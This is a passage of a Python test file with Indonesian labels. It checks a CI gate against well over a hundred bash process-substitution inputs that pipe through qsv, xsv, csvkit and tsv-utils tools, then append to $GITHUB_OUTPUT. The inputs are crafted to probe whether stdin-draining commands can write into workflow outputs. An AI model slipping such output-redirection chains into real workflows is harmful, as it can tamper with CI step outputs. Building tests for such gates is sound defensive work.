    skenario_substitusi(tmp, 'sub1216',
                        '> >(tsv-select -f 1 --rest last; cat >> "$GITHUB_OUTPUT")',
                        '--rest tsv-select bernilai: gerbang gagal (Audit 2112)', False)

    skenario_substitusi(tmp, 'sub1217',
                        '> >(tsv-select; cat >> "$GITHUB_OUTPUT")',
                        'tsv-select tanpa -f/-e galat: gerbang lolos (Audit 2113)', True)

    skenario_substitusi(tmp, 'sub1218',
                        '> >(csvcut; cat >> "$GITHUB_OUTPUT")',
                        'csvcut menerima data terpipa: gerbang gagal (Audit 2114)', False)

    skenario_substitusi(tmp, 'sub1219',
                        '> >(csvgrep -c 1 -r foo; cat >> "$GITHUB_OUTPUT")',
                        'csvgrep -c + pencocok menguras: gerbang gagal (Audit 2115)', False)

    skenario_substitusi(tmp, 'sub1220',
                        '> >(csvstat; cat >> "$GITHUB_OUTPUT")',
                        'csvstat menerima data terpipa: gerbang gagal (Audit 2116)', False)

    skenario_substitusi(tmp, 'sub1221',
                        '> >(xsv cat rows; cat >> "$GITHUB_OUTPUT")',
                        'xsv cat rows membaca stdin: gerbang gagal (Audit 2117)', False)

    skenario_substitusi(tmp, 'sub3228',
                        '> >(xsv cat rows file.csv -; cat >> "$GITHUB_OUTPUT")',
                        "xsv cat rows berkas + '-': stdin dibaca: gerbang gagal (Audit 3228)", False)

    skenario_substitusi(tmp, 'sub3228b',
                        '> >(xsv cat rows - file.csv; cat >> "$GITHUB_OUTPUT")',
                        "xsv cat rows '-' di awal: stdin dibaca: gerbang gagal (Audit 3228)", False)

    skenario_substitusi(tmp, 'sub3228c',
                        '> >(xsv cat columns file.csv -; cat >> "$GITHUB_OUTPUT")',
                        "xsv cat columns berkas + '-': stdin dibaca: gerbang gagal (Audit 3228)", False)

    skenario_substitusi(tmp, 'sub3228d',
                        '> >(xsv cat file.csv -; cat >> "$GITHUB_OUTPUT")',
                        'xsv cat tanpa rows/columns: galat docopt: gerbang lolos (Audit 3228)', True)

    skenario_substitusi(tmp, 'sub3228e',
                        '> >(qsv cat rows file.csv -; cat >> "$GITHUB_OUTPUT")',
                        "qsv cat rows berkas + '-': stdin dibaca: gerbang gagal (Audit 3228)", False)

    skenario_substitusi(tmp, 'sub3228f',
                        '> >(qsv cat rowskey file.csv -; cat >> "$GITHUB_OUTPUT")',
                        "qsv cat rowskey berkas + '-': stdin dibaca: gerbang gagal (Audit 3228)", False)

    skenario_substitusi(tmp, 'sub3228g',
                        '> >(qsv cat rows --group-by=fname -; cat >> "$GITHUB_OUTPUT")',
                        "qsv cat rows --group-by=fname '-': opsi tak dikenal, galat docopt: gerbang lolos (Audit 3228)", True)

    skenario_substitusi(tmp, 'sub3228h',
                        '> >(qsv cat rows --group-by fname file.csv; cat >> "$GITHUB_OUTPUT")',
                        'qsv cat rows --group-by tanpa operand stdin: galat docopt: gerbang lolos (Audit 3228)', True)

    skenario_substitusi(tmp, 'sub3228i',
                        '> >(qsv cat rows --bogus x -; cat >> "$GITHUB_OUTPUT")',
                        "qsv cat rows opsi panjang tak dikenal + '-': galat docopt: gerbang lolos (Audit 3228)", True)

    skenario_substitusi(tmp, 'sub3228j',
                        '> >(xsv cat rows --group-by fname -; cat >> "$GITHUB_OUTPUT")',
                        "xsv cat rows --group-by fname '-': opsi tak dikenal, galat docopt: gerbang lolos (Audit 3228)", True)

    skenario_substitusi(tmp, 'sub3228k',
                        '> >(qsv cat rows --group fname -; cat >> "$GITHUB_OUTPUT")',
                        "qsv cat rows --group fname '-': kontrol, opsi sah tetap menguras (Audit 3228)", False)

    skenario_substitusi(tmp, 'sub3228l',
                        '> >(qsv cat rows -d, file.csv -; cat >> "$GITHUB_OUTPUT")',
                        "qsv cat rows -d, berkas + '-': kontrol, opsi bernilai pendek tetap menguras (Audit 3228)", False)

    skenario_substitusi(tmp, 'sub3301',
                        '> >(qsv count --bogus -; cat >> "$GITHUB_OUTPUT")',
                        "qsv count opsi tak dikenal: galat docopt: gerbang lolos (Audit 3287)", True)

    skenario_substitusi(tmp, 'sub3301b',
                        '> >(qsv select --bogus 1 -; cat >> "$GITHUB_OUTPUT")',
                        "qsv select opsi tak dikenal: galat docopt: gerbang lolos (Audit 3287)", True)

    skenario_substitusi(tmp, 'sub3301c',
                        '> >(xsv stats --bogus -; cat >> "$GITHUB_OUTPUT")',
                        "xsv stats opsi tak dikenal: galat docopt: gerbang lolos (Audit 3287)", True)

    skenario_substitusi(tmp, 'sub3301d',
                        '> >(qsv cat rows --pad=x -; cat >> "$GITHUB_OUTPUT")',
                        "qsv cat rows bendera bool dengan =nilai: galat docopt: gerbang lolos (Audit 3288)", True)

    skenario_substitusi(tmp, 'sub3301e',
                        '> >(xsv cat rows --pad=x -; cat >> "$GITHUB_OUTPUT")',
                        "xsv cat rows bendera bool dengan =nilai: galat docopt: gerbang lolos (Audit 3288)", True)

    skenario_substitusi(tmp, 'sub3301f',
                        '> >(qsv datefmt --no-headers=x col; cat >> "$GITHUB_OUTPUT")',
                        "qsv datefmt bendera bool dengan =nilai: galat docopt: gerbang lolos (Audit 3288)", True)

    skenario_substitusi(tmp, 'sub1222',
                        '> >(tsv-filter; cat >> "$GITHUB_OUTPUT")',
                        'tsv-filter membaca standard input: gerbang gagal (Audit 2118)', False)

    skenario_substitusi(tmp, 'sub1223',
                        '> >(tsv-append; cat >> "$GITHUB_OUTPUT")',
                        'tsv-append tanpa berkas stdin: gerbang gagal (Audit 2119)', False)

    skenario_substitusi(tmp, 'sub1224',
                        '> >(csvgrep -c1 -rfoo; cat >> "$GITHUB_OUTPUT")',
                        'pencocok csvgrep merekat terdeteksi: gerbang gagal (Audit 2120)', False)

    skenario_substitusi(tmp, 'sub1225',
                        '> >(xsv search pola; cat >> "$GITHUB_OUTPUT")',
                        'xsv search membaca stdin: gerbang gagal (Audit 2121)', False)

    skenario_substitusi(tmp, 'sub1226',
                        '> >(csvsort; cat >> "$GITHUB_OUTPUT")',
                        'csvsort menerima data terpipa: gerbang gagal (Audit 2122)', False)

    skenario_substitusi(tmp, 'sub1227',
                        '> >(tsv-summarize --count; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize membaca standard input: gerbang gagal (Audit 2123)', False)

    skenario_substitusi(tmp, 'sub1228',
                        '> >(qsv search pola; cat >> "$GITHUB_OUTPUT")',
                        'qsv search membaca stdin: gerbang gagal (Audit 2124)', False)

    skenario_substitusi(tmp, 'sub1229',
                        '> >(csvjoin - b.csv; cat >> "$GITHUB_OUTPUT")',
                        "csvjoin operand '-' adalah stdin: gerbang gagal (Audit 2125)", False)

    skenario_substitusi(tmp, 'sub1230',
                        '> >(csvstack -; cat >> "$GITHUB_OUTPUT")',
                        "csvstack operand '-' adalah stdin: gerbang gagal (Audit 2126)", False)

    skenario_substitusi(tmp, 'sub1231',
                        '> >(tsv-join -f luar.tsv; cat >> "$GITHUB_OUTPUT")',
                        'tsv-join -f tanpa berkas data stdin: gerbang gagal (Audit 2127)', False)

    skenario_substitusi(tmp, 'sub1232',
                        '> >(qsv search --flag F pola; cat >> "$GITHUB_OUTPUT")',
                        'qsv search --flag bernilai: gerbang gagal (Audit 2131)', False)

    skenario_substitusi(tmp, 'sub1233',
                        '> >(xsv search -s 1 pola; cat >> "$GITHUB_OUTPUT")',
                        'xsv search -s kolom resmi: gerbang gagal (Audit 2132)', False)

    skenario_substitusi(tmp, 'sub1234',
                        '> >(csvjoin --inner - a.csv; cat >> "$GITHUB_OUTPUT")',
                        '--inner csvjoin ditolak: gerbang lolos (Audit 2133)', True)

    skenario_substitusi(tmp, 'sub1235',
                        '> >(tsv-join -f luar.tsv --append-fields 3; cat >> "$GITHUB_OUTPUT")',
                        'tsv-join --append-fields bernilai: gerbang gagal (Audit 2134)', False)

    skenario_substitusi(tmp, 'sub1236',
                        '> >(tsv-join -f - data.tsv; cat >> "$GITHUB_OUTPUT")',
                        'tsv-join filter dari stdin: gerbang gagal (Audit 2135)', False)

    skenario_substitusi(tmp, 'sub1237',
                        '> >(tsv-summarize --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'operasi tsv-summarize bernilai: gerbang gagal (Audit 2136)', False)

    skenario_substitusi(tmp, 'sub1238',
                        '> >(csvformat; cat >> "$GITHUB_OUTPUT")',
                        'csvformat menerima data terpipa: gerbang gagal (Audit 2138)', False)

    skenario_substitusi(tmp, 'sub1239',
                        '> >(sql2csv; cat >> "$GITHUB_OUTPUT")',
                        'sql2csv kueri dari stdin: gerbang gagal (Audit 2139)', False)

    skenario_substitusi(tmp, 'sub1240',
                        '> >(tsv-uniq; cat >> "$GITHUB_OUTPUT")',
                        'tsv-uniq membaca standard input: gerbang gagal (Audit 2140)', False)

    skenario_substitusi(tmp, 'sub1241',
                        '> >(qsv apply operations trim kolom; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply operations stdin: gerbang gagal (Audit 2141)', False)

    skenario_substitusi(tmp, 'sub1242',
                        '> >(qsv slice; cat >> "$GITHUB_OUTPUT")',
                        'qsv slice membaca stdin: gerbang gagal (Audit 2142)', False)

    skenario_substitusi(tmp, 'sub1243',
                        '> >(xsv slice; cat >> "$GITHUB_OUTPUT")',
                        'xsv slice membaca stdin: gerbang gagal (Audit 2143)', False)

    skenario_substitusi(tmp, 'sub1244',
                        '> >(tsv-join -f luar.tsv --delimiter X; cat >> "$GITHUB_OUTPUT")',
                        'tsv-join --delimiter bernilai: gerbang gagal (Audit 2144)', False)

    skenario_substitusi(tmp, 'sub1245',
                        '> >(tsv-summarize --quantile 1; cat >> "$GITHUB_OUTPUT")',
                        'operasi tsv-summarize diperluas: gerbang gagal (Audit 2145)', False)

    skenario_substitusi(tmp, 'sub1246',
                        '> >(tsv-summarize --variance 1; cat >> "$GITHUB_OUTPUT")',
                        '--variance hantu ditolak: gerbang lolos (Audit 2146)', True)

    skenario_substitusi(tmp, 'sub1247',
                        '> >(csvformat -D \'|\' ;; cat >> "$GITHUB_OUTPUT")',
                        'opsi keluaran csvformat bernilai: gerbang gagal (Audit 2147)', False)

    skenario_substitusi(tmp, 'sub1248',
                        '> >(qsv apply dynfmt --formatstr X --new-column Y; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply dynfmt stdin: gerbang gagal (Audit 2148)', False)

    skenario_substitusi(tmp, 'sub1249',
                        '> >(qsv stats; cat >> "$GITHUB_OUTPUT")',
                        'qsv stats membaca stdin: gerbang gagal (Audit 2151)', False)

    skenario_substitusi(tmp, 'sub1250',
                        '> >(qsv headers; cat >> "$GITHUB_OUTPUT")',
                        'qsv headers membaca stdin: gerbang gagal (Audit 2152)', False)

    skenario_substitusi(tmp, 'sub1251',
                        '> >(csvsql; cat >> "$GITHUB_OUTPUT")',
                        'csvsql data CSV dari stdin: gerbang gagal (Audit 2153)', False)

    skenario_substitusi(tmp, 'sub1252',
                        '> >(xsv headers; cat >> "$GITHUB_OUTPUT")',
                        'xsv headers membaca stdin: gerbang gagal (Audit 2154)', False)

    skenario_substitusi(tmp, 'sub1253',
                        '> >(qsv stats -s 1; cat >> "$GITHUB_OUTPUT")',
                        'qsv stats opsi bernilai lengkap: gerbang gagal (Audit 2155)', False)

    skenario_substitusi(tmp, 'sub1254',
                        '> >(tsv-summarize --mad 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize --mad bernilai: gerbang gagal (Audit 2156)', False)

    skenario_substitusi(tmp, 'sub1255',
                        '> >(csvsql --tables t; cat >> "$GITHUB_OUTPUT")',
                        'csvsql opsi bernilai lengkap: gerbang gagal (Audit 2157)', False)

    skenario_substitusi(tmp, 'sub1256',
                        '> >(xsv flatten; cat >> "$GITHUB_OUTPUT")',
                        'xsv flatten membaca stdin: gerbang gagal (Audit 2159)', False)

    skenario_substitusi(tmp, 'sub1257',
                        '> >(xsv fmt; cat >> "$GITHUB_OUTPUT")',
                        'xsv fmt membaca stdin: gerbang gagal (Audit 2160)', False)

    skenario_substitusi(tmp, 'sub1258',
                        '> >(xsv input; cat >> "$GITHUB_OUTPUT")',
                        'xsv input membaca stdin: gerbang gagal (Audit 2161)', False)

    skenario_substitusi(tmp, 'sub1259',
                        '> >(xsv table; cat >> "$GITHUB_OUTPUT")',
                        'xsv table membaca stdin: gerbang gagal (Audit 2162)', False)

    skenario_substitusi(tmp, 'sub1260',
                        '> >(xsv sort; cat >> "$GITHUB_OUTPUT")',
                        'xsv sort membaca stdin: gerbang gagal (Audit 2163)', False)

    skenario_substitusi(tmp, 'sub1261',
                        '> >(xsv sample 5; cat >> "$GITHUB_OUTPUT")',
                        'xsv sample membaca stdin: gerbang gagal (Audit 2164)', False)

    skenario_substitusi(tmp, 'sub1262',
                        '> >(xsv flatten --condense 5; cat >> "$GITHUB_OUTPUT")',
                        'xsv flatten bentuk panjang bernilai: gerbang gagal (Audit 2165)', False)

    skenario_substitusi(tmp, 'sub1263',
                        '> >(xsv table --width 40; cat >> "$GITHUB_OUTPUT")',
                        'xsv table bentuk panjang bernilai: gerbang gagal (Audit 2166)', False)

    skenario_substitusi(tmp, 'sub1264',
                        '> >(xsv sample -; cat >> "$GITHUB_OUTPUT")',
                        "xsv sample '-' galat parse: gerbang lolos (Audit 2167)", True)

    skenario_substitusi(tmp, 'sub1265',
                        '> >(xsv sort -r; cat >> "$GITHUB_OUTPUT")',
                        'xsv sort -r tak dikenal: gerbang lolos (Audit 2168)', True)

    skenario_substitusi(tmp, 'sub1266',
                        '> >(qsv stats --cache-threshold 100; cat >> "$GITHUB_OUTPUT")',
                        'qsv stats cache-threshold bernilai: gerbang gagal (Audit 2169)', False)

    skenario_substitusi(tmp, 'sub1267',
                        '> >(qsv headers -d \';\'; cat >> "$GITHUB_OUTPUT")',
                        'qsv headers delimiter bernilai: gerbang gagal (Audit 2170)', False)

    skenario_substitusi(tmp, 'sub1268',
                        '> >(xsv select 1; cat >> "$GITHUB_OUTPUT")',
                        'xsv select membaca stdin: gerbang gagal (Audit 2171)', False)

    skenario_substitusi(tmp, 'sub1269',
                        '> >(xsv split outdir; cat >> "$GITHUB_OUTPUT")',
                        'xsv split membaca stdin: gerbang gagal (Audit 2172)', False)

    skenario_substitusi(tmp, 'sub1270',
                        '> >(qsv validate; cat >> "$GITHUB_OUTPUT")',
                        'qsv validate membaca stdin: gerbang gagal (Audit 2173)', False)

    skenario_substitusi(tmp, 'sub1271',
                        '> >(qsv schema; cat >> "$GITHUB_OUTPUT")',
                        'qsv schema membaca stdin: gerbang gagal (Audit 2174)', False)

    skenario_substitusi(tmp, 'sub1272',
                        '> >(xsv sample abc; cat >> "$GITHUB_OUTPUT")',
                        'xsv sample ukuran bukan angka: gerbang lolos (Audit 2175)', True)

    skenario_substitusi(tmp, 'sub1273',
                        '> >(xsv split --filename potong.csv outdir; cat >> "$GITHUB_OUTPUT")',
                        'xsv split template tanpa kurung: gerbang lolos (Audit 2176)', True)

    skenario_substitusi(tmp, 'sub1274',
                        '> >(qsv sort; cat >> "$GITHUB_OUTPUT")',
                        'qsv sort membaca stdin: gerbang gagal (Audit 2178)', False)

    skenario_substitusi(tmp, 'sub1275',
                        '> >(qsv select 1; cat >> "$GITHUB_OUTPUT")',
                        'qsv select membaca stdin: gerbang gagal (Audit 2179)', False)

    skenario_substitusi(tmp, 'sub1276',
                        '> >(qsv sample 5; cat >> "$GITHUB_OUTPUT")',
                        'qsv sample membaca stdin: gerbang gagal (Audit 2180)', False)

    skenario_substitusi(tmp, 'sub1277',
                        '> >(qsv split outdir; cat >> "$GITHUB_OUTPUT")',
                        'qsv split membaca stdin: gerbang gagal (Audit 2181)', False)

    skenario_substitusi(tmp, 'sub1278',
                        '> >(qsv join 1 - 2 b.csv; cat >> "$GITHUB_OUTPUT")',
                        'qsv join stdin lewat strip: gerbang gagal (Audit 2182)', False)

    skenario_substitusi(tmp, 'sub1279',
                        '> >(qsv dedup; cat >> "$GITHUB_OUTPUT")',
                        'qsv dedup membaca stdin: gerbang gagal (Audit 2183)', False)

    skenario_substitusi(tmp, 'sub1280',
                        '> >(qsv sample abc; cat >> "$GITHUB_OUTPUT")',
                        'qsv sample ukuran bukan angka: gerbang lolos (Audit 2184)', True)

    skenario_substitusi(tmp, 'sub1281',
                        '> >(qsv split --filename potong.csv outdir; cat >> "$GITHUB_OUTPUT")',
                        'qsv split template tanpa kurung: gerbang lolos (Audit 2185)', True)

    skenario_substitusi(tmp, 'sub1282',
                        '> >(qsv sort - -; cat >> "$GITHUB_OUTPUT")',
                        'operand strip ganda masukan tunggal: gerbang lolos (Audit 2186)', True)

    skenario_substitusi(tmp, 'sub1283',
                        '> >(xsv sample 18446744073709551616; cat >> "$GITHUB_OUTPUT")',
                        'xsv sample ukuran meluap u64: gerbang lolos (Audit 2187)', True)

    skenario_substitusi(tmp, 'sub1284',
                        '> >(xsv partition 1 outdir; cat >> "$GITHUB_OUTPUT")',
                        'xsv partition membaca stdin: gerbang gagal (Audit 2189)', False)

    skenario_substitusi(tmp, 'sub1285',
                        '> >(xsv stats; cat >> "$GITHUB_OUTPUT")',
                        'xsv stats membaca stdin: gerbang gagal (Audit 2190)', False)

    skenario_substitusi(tmp, 'sub1286',
                        '> >(xsv stats --jobs 4; cat >> "$GITHUB_OUTPUT")',
                        'xsv stats jobs bernilai: gerbang gagal (Audit 2191)', False)

    skenario_substitusi(tmp, 'sub1287',
                        '> >(xsv partition -p 2 1 outdir; cat >> "$GITHUB_OUTPUT")',
                        'xsv partition prefix-length bernilai: gerbang gagal (Audit 2192)', False)

    skenario_substitusi(tmp, 'sub1288',
                        '> >(xsv partition --filename potong.csv 1 outdir; cat >> "$GITHUB_OUTPUT")',
                        'xsv partition template tanpa kurung: gerbang lolos (Audit 2193)', True)

    skenario_substitusi(tmp, 'sub1289',
                        '> >(qsv apply calcconv --formatstr {a} --new-column n; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply calcconv membaca stdin: gerbang gagal (Audit 2194)', False)

    skenario_substitusi(tmp, 'sub1290',
                        '> >(qsv apply datefmt kolom; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply datefmt hantu: gerbang lolos (Audit 2195)', True)

    skenario_substitusi(tmp, 'sub1291',
                        '> >(qsv apply operations upper nama -r baru -; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply operations opsi bernilai: gerbang gagal (Audit 2196)', False)

    skenario_substitusi(tmp, 'sub1292',
                        '> >(qsv apply dynfmt -f {a} -c baru; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply dynfmt pendek bernilai: gerbang gagal (Audit 2197)', False)

    skenario_substitusi(tmp, 'sub1293',
                        '> >(qsv apply dynfmt --formatstr {a} --new-column n - ekstra; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply dynfmt operand berlebih: gerbang lolos (Audit 2198)', True)

    skenario_substitusi(tmp, 'sub1294',
                        '> >(qsv apply emptyreplace -R X kolom; cat >> "$GITHUB_OUTPUT")',
                        'qsv apply emptyreplace -R bernilai: gerbang gagal (Audit 2199)', False)

    skenario_substitusi(tmp, 'sub1295',
                        '> >(qsv sample 1_000; cat >> "$GITHUB_OUTPUT")',
                        'qsv sample underscore ditolak f64: gerbang lolos (Audit 2200)', True)

    skenario_substitusi(tmp, 'sub1296',
                        '> >(qsv transpose; cat >> "$GITHUB_OUTPUT")',
                        'qsv transpose membaca stdin: gerbang gagal (Audit 2203)', False)

    skenario_substitusi(tmp, 'sub1297',
                        '> >(qsv reverse; cat >> "$GITHUB_OUTPUT")',
                        'qsv reverse membaca stdin: gerbang gagal (Audit 2204)', False)

    skenario_substitusi(tmp, 'sub1298',
                        '> >(qsv rename new; cat >> "$GITHUB_OUTPUT")',
                        'qsv rename membaca stdin: gerbang gagal (Audit 2205)', False)

    skenario_substitusi(tmp, 'sub1299',
                        '> >(qsv replace pola ganti; cat >> "$GITHUB_OUTPUT")',
                        'qsv replace membaca stdin: gerbang gagal (Audit 2206)', False)

    skenario_substitusi(tmp, 'sub1300',
                        '> >(qsv to xlsx data.xlsx -; cat >> "$GITHUB_OUTPUT")',
                        'qsv to membaca stdin: gerbang gagal (Audit 2207)', False)

    skenario_substitusi(tmp, 'sub1301',
                        '> >(qsv sqlp - \'select 1\'; cat >> "$GITHUB_OUTPUT")',
                        'qsv sqlp stdin lewat strip: gerbang gagal (Audit 2208)', False)

    skenario_substitusi(tmp, 'sub1302',
                        '> >(qsv sqlp data.csv --format - \'select 1\'; cat >> "$GITHUB_OUTPUT")',
                        'qsv sqlp nilai opsi strip: gerbang lolos (Audit 2211)', True)

    skenario_substitusi(tmp, 'sub1303',
                        '> >(xsv fixlengths -l 5; cat >> "$GITHUB_OUTPUT")',
                        'xsv fixlengths length membaca stdin: gerbang gagal (Audit 2212)', False)

    skenario_substitusi(tmp, 'sub1304',
                        '> >(qsv behead; cat >> "$GITHUB_OUTPUT")',
                        'qsv behead membaca stdin: gerbang gagal (Audit 2213)', False)

    skenario_substitusi(tmp, 'sub1305',
                        '> >(qsv snappy compress; cat >> "$GITHUB_OUTPUT")',
                        'qsv snappy compress membaca stdin: gerbang gagal (Audit 2214)', False)

    skenario_substitusi(tmp, 'sub1306',
                        '> >(qsv fetch kolom; cat >> "$GITHUB_OUTPUT")',
                        'qsv fetch membaca stdin: gerbang gagal (Audit 2215)', False)

    skenario_substitusi(tmp, 'sub1307',
                        '> >(xsv fixlengths -l 5 -o hasil.csv; cat >> "$GITHUB_OUTPUT")',
                        'xsv fixlengths output bernilai: gerbang gagal (Audit 2216)', False)

    skenario_substitusi(tmp, 'sub1308',
                        '> >(qsv snappy compress -; cat >> "$GITHUB_OUTPUT")',
                        'qsv snappy strip bukan stdin: gerbang lolos (Audit 2217)', True)

    skenario_substitusi(tmp, 'sub1309',
                        '> >(xsv fixlengths -l 0; cat >> "$GITHUB_OUTPUT")',
                        'xsv fixlengths panjang nol ditolak: gerbang lolos (Audit 2218)', True)

    skenario_substitusi(tmp, 'sub1310',
                        '> >(qsv input; cat >> "$GITHUB_OUTPUT")',
                        'qsv input membaca stdin: gerbang gagal (Audit 2220)', False)

    skenario_substitusi(tmp, 'sub1311',
                        '> >(qsv luau map kolom skrip; cat >> "$GITHUB_OUTPUT")',
                        'qsv luau map membaca stdin: gerbang gagal (Audit 2221)', False)

    skenario_substitusi(tmp, 'sub1312',
                        '> >(qsv py map kolom skrip; cat >> "$GITHUB_OUTPUT")',
                        'qsv py map membaca stdin: gerbang gagal (Audit 2222)', False)

    skenario_substitusi(tmp, 'sub1313',
                        '> >(qsv foreach kolom perintah; cat >> "$GITHUB_OUTPUT")',
                        'qsv foreach membaca stdin: gerbang gagal (Audit 2223)', False)

    skenario_substitusi(tmp, 'sub1314',
                        '> >(xsv fixlengths -l 00; cat >> "$GITHUB_OUTPUT")',
                        'xsv fixlengths panjang 00 ditolak: gerbang lolos (Audit 2224)', True)

    skenario_substitusi(tmp, 'sub1315',
                        '> >(qsv extsort; cat >> "$GITHUB_OUTPUT")',
                        'qsv extsort membaca stdin: gerbang gagal (Audit 2227)', False)

    skenario_substitusi(tmp, 'sub1316',
                        '> >(qsv partition kolom outdir; cat >> "$GITHUB_OUTPUT")',
                        'qsv partition membaca stdin: gerbang gagal (Audit 2228)', False)

    skenario_substitusi(tmp, 'sub1317',
                        '> >(qsv sortcheck; cat >> "$GITHUB_OUTPUT")',
                        'qsv sortcheck membaca stdin: gerbang gagal (Audit 2229)', False)

    skenario_substitusi(tmp, 'sub1318',
                        '> >(qsv frequency; cat >> "$GITHUB_OUTPUT")',
                        'qsv frequency membaca stdin: gerbang gagal (Audit 2230)', False)

    skenario_substitusi(tmp, 'sub1319',
                        '> >(csvpy data.csv; cat >> "$GITHUB_OUTPUT")',
                        'csvpy berkas masuk REPL stdin: gerbang gagal (Audit 2231)', False)

    skenario_substitusi(tmp, 'sub1320',
                        '> >(qsv extsort -s; cat >> "$GITHUB_OUTPUT")',
                        'qsv extsort -s gantung: galat - gerbang lolos (Audit 2235)', True)

    skenario_substitusi(tmp, 'sub1321',
                        '> >(qsv extsort -s col; cat >> "$GITHUB_OUTPUT")',
                        'qsv extsort -s col tanpa masukan: penguras - gerbang gagal (Audit 2235)', False)

    skenario_substitusi(tmp, 'sub1322',
                        '> >(xsv frequency; cat >> "$GITHUB_OUTPUT")',
                        'xsv frequency polos: penguras - gerbang gagal (Audit 2236)', False)

    skenario_substitusi(tmp, 'sub1323',
                        '> >(xsv frequency data.csv; cat >> "$GITHUB_OUTPUT")',
                        'xsv frequency berkas: bukan penguras - gerbang lolos (Audit 2236)', True)

    skenario_substitusi(tmp, 'sub1324',
                        '> >(qsv geocode suggest kolom; cat >> "$GITHUB_OUTPUT")',
                        'qsv geocode suggest kolom tanpa masukan: penguras - gerbang gagal (Audit 2237)', False)

    skenario_substitusi(tmp, 'sub1325',
                        '> >(qsv geocode suggestnow paris; cat >> "$GITHUB_OUTPUT")',
                        'qsv geocode suggestnow lokasi harfiah: bukan penguras - gerbang lolos (Audit 2237)', True)

    skenario_substitusi(tmp, 'sub1326',
                        '> >(qsv describegpt; cat >> "$GITHUB_OUTPUT")',
                        'qsv describegpt polos: penguras - gerbang gagal (Audit 2238)', False)

    skenario_substitusi(tmp, 'sub1327',
                        '> >(csvjson; cat >> "$GITHUB_OUTPUT")',
                        'csvjson polos: penguras - gerbang gagal (Audit 2239)', False)

    skenario_substitusi(tmp, 'sub1328',
                        '> >(qsv cat rows --group fname; cat >> "$GITHUB_OUTPUT")',
                        'qsv cat rows --group fname tanpa masukan: penguras - gerbang gagal (Audit 2240)', False)

    skenario_substitusi(tmp, 'sub1329',
                        '> >(qsv cat rows --group-by fname -; cat >> "$GITHUB_OUTPUT")',
                        'qsv cat rows --group-by hantu: galat docopt - gerbang lolos (Audit 2240)', True)

    skenario_substitusi(tmp, 'sub1330',
                        '> >(qsv searchset pola.txt; cat >> "$GITHUB_OUTPUT")',
                        'qsv searchset tanpa masukan: penguras - gerbang gagal (Audit 2241)', False)

    skenario_substitusi(tmp, 'sub1331',
                        '> >(csvclean; cat >> "$GITHUB_OUTPUT")',
                        'csvclean polos: berhenti tanpa pengaktif - gerbang lolos (Audit 2242, dibalik Audit 2390)', True)

    skenario_substitusi(tmp, 'sub1332',
                        '> >(qsv describegpt --fewshot-examples data.csv; cat >> "$GITHUB_OUTPUT")',
                        'qsv describegpt --fewshot-examples boolean: bukan penguras - gerbang lolos (Audit 2243)', True)

    skenario_substitusi(tmp, 'sub1333',
                        '> >(qsv describegpt --limit 5; cat >> "$GITHUB_OUTPUT")',
                        'qsv describegpt --limit hantu: galat docopt - gerbang lolos (Audit 2243)', True)

    skenario_substitusi(tmp, 'sub1334',
                        '> >(csvjson -; cat >> "$GITHUB_OUTPUT")',
                        "csvjson '-': penguras - gerbang gagal (Audit 2244)", False)

    skenario_substitusi(tmp, 'sub1335',
                        '> >(csvlook -; cat >> "$GITHUB_OUTPUT")',
                        "csvlook '-': penguras - gerbang gagal (Audit 2244)", False)

    skenario_substitusi(tmp, 'sub1336',
                        '> >(csvgrep -c 1 -r x -; cat >> "$GITHUB_OUTPUT")',
                        "csvgrep '-': penguras - gerbang gagal (Audit 2244)", False)

    skenario_substitusi(tmp, 'sub1337',
                        '> >(qsv blake3; cat >> "$GITHUB_OUTPUT")',
                        'qsv blake3 polos: penguras - gerbang gagal (Audit 2245)', False)

    skenario_substitusi(tmp, 'sub1338',
                        '> >(qsv blake3 data.csv; cat >> "$GITHUB_OUTPUT")',
                        'qsv blake3 berkas: bukan penguras - gerbang lolos (Audit 2245)', True)

    skenario_substitusi(tmp, 'sub1339',
                        '> >(qsv color; cat >> "$GITHUB_OUTPUT")',
                        'qsv color polos: penguras - gerbang gagal (Audit 2246)', False)

    skenario_substitusi(tmp, 'sub1340',
                        '> >(qsv datefmt kolom; cat >> "$GITHUB_OUTPUT")',
                        'qsv datefmt kolom tanpa masukan: penguras - gerbang gagal (Audit 2247)', False)

    skenario_substitusi(tmp, 'sub1341',
                        '> >(qsv denull; cat >> "$GITHUB_OUTPUT")',
                        'qsv denull polos: penguras - gerbang gagal (Audit 2248)', False)

    skenario_substitusi(tmp, 'sub1342',
                        '> >(qsv enum; cat >> "$GITHUB_OUTPUT")',
                        'qsv enum polos: penguras - gerbang gagal (Audit 2249)', False)

    skenario_substitusi(tmp, 'sub1343',
                        '> >(qsv explode kolom ,; cat >> "$GITHUB_OUTPUT")',
                        'qsv explode tanpa masukan: penguras - gerbang gagal (Audit 2250)', False)

    skenario_substitusi(tmp, 'sub1344',
                        '> >(qsv extdedup; cat >> "$GITHUB_OUTPUT")',
                        'qsv extdedup polos: penguras - gerbang gagal (Audit 2251)', False)

    skenario_substitusi(tmp, 'sub1345',
                        '> >(qsv fetchpost urlkol daftar; cat >> "$GITHUB_OUTPUT")',
                        'qsv fetchpost tanpa masukan: penguras - gerbang gagal (Audit 2252)', False)

    skenario_substitusi(tmp, 'sub1346',
                        '> >(qsv fill grup; cat >> "$GITHUB_OUTPUT")',
                        'qsv fill tanpa masukan: penguras - gerbang gagal (Audit 2253)', False)

    skenario_substitusi(tmp, 'sub1347',
                        '> >(qsv fixedwidth; cat >> "$GITHUB_OUTPUT")',
                        'qsv fixedwidth polos: penguras - gerbang gagal (Audit 2254)', False)

    skenario_substitusi(tmp, 'sub1348',
                        '> >(qsv flatten; cat >> "$GITHUB_OUTPUT")',
                        'qsv flatten polos: penguras - gerbang gagal (Audit 2255)', False)

    skenario_substitusi(tmp, 'sub1349',
                        '> >(qsv fmt; cat >> "$GITHUB_OUTPUT")',
                        'qsv fmt polos: penguras - gerbang gagal (Audit 2256)', False)

    skenario_substitusi(tmp, 'sub1350',
                        '> >(qsv implode -k a -v b ,; cat >> "$GITHUB_OUTPUT")',
                        'qsv implode tanpa masukan: penguras - gerbang gagal (Audit 2257)', False)

